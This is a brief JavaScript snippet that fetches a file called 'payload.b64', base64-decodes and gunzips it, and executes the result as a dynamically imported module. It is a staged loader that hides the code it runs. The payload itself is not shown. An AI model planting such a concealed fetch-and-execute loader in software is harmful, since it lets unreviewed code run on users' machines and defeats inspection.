const r=await fetch('./payload.b64',{cache:'no-store'});
const b=(await r.text()).replace(/\s+/g,'');
const bin=Uint8Array.from(atob(b),c=>c.charCodeAt(0));
const t=await new Response(new Blob([bin]).stream().pipeThrough(new DecompressionStream('gzip'))).text();
await import(URL.createObjectURL(new Blob([t],{type:'text/javascript'})));
